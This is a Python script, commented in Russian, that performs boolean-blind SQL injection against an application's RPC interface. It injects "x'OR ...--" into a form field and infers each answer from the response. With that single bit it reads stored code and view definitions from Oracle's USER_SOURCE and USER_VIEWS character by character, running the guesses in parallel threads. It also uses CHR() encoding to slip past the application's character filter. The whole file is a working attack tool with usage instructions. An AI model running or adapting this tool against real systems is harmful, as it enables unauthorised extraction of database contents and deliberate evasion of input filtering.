"""Извлечение текста из строк USER_SOURCE / USER_VIEWS через булев канал.

Текст в базе лежит построчно, поэтому строку читаем посимвольно. Чтобы
скалярный подзапрос всегда возвращал ровно одну строку, берём MIN(TEXT) по
отобранным строкам. Символ определяется перебором кандидатов: буквы, цифры и
пробел сравниваем литералами, остальное — через CHR(), потому что фильтр
приложения режет '%', ';', '|', '&', '<', '>'.

    python3 extract_text.py --filter "INSTR(TEXT,'DENT')!=0" --start 1 --count 40
"""
import argparse
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame_v, request, decode  # noqa: E402

FIO = 'Тест'
MAX_COND = 93
SAFE = (list(' ') + [chr(c) for c in range(48, 58)] + [chr(c) for c in range(65, 91)]
        + [chr(c) for c in range(97, 123)] + list('.,()_+-*/=:'))
UNSAFE = [chr(c) for c in range(33, 127) if chr(c) not in SAFE]


def truth(cond):
    """Один бит: истинно ли условие (скалярный подзапрос исполняется)."""
    if len(cond) > MAX_COND:
        raise ValueError('условие длиннее %d символов: %d' % (MAX_COND, len(cond)))
    frame = build_frame_v(ident='', fio=FIO, unp="x'OR " + cond + "--", mode=10, doctype=12)
    st, data, el = request(frame)
    return '//OK[' in decode(data)


def _expr(pos, view, where):
    return "(SELECT SUBSTR(MIN(TEXT),%d,1) FROM %s WHERE %s)" % (pos, view, where)


def char_at(pos, view, where):
    """Символ на позиции pos (с 1) минимальной строки, попавшей под where."""
    expr = _expr(pos, view, where)
    for ch in SAFE:
        if truth("%s='%s'" % (expr, ch)):
            return ch
    for ch in UNSAFE:
        if truth("%s=CHR(%d)" % (expr, ord(ch))):
            return ch
    return '?'


def read_window(start, count, view, where, workers=6):
    positions = list(range(start, start + count))
    with ThreadPoolExecutor(max_workers=workers) as pool:
        chars = list(pool.map(lambda p: char_at(p, view, where), positions))
    return ''.join(chars)


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument('--view', default='USER_SOURCE', help='USER_SOURCE или USER_VIEWS')
    ap.add_argument('--filter', required=True, help='условие отбора строки')
    ap.add_argument('--start', type=int, default=1, help='позиция чтения (с 1)')
    ap.add_argument('--count', type=int, default=40, help='число символов')
    ap.add_argument('--workers', type=int, default=6)
    args = ap.parse_args()

    text = read_window(args.start, args.count, args.view, args.filter, args.workers)
    print(text)
    print('\n--- позиции %d..%d ---' % (args.start, args.start + args.count - 1))


if __name__ == '__main__':
    main()
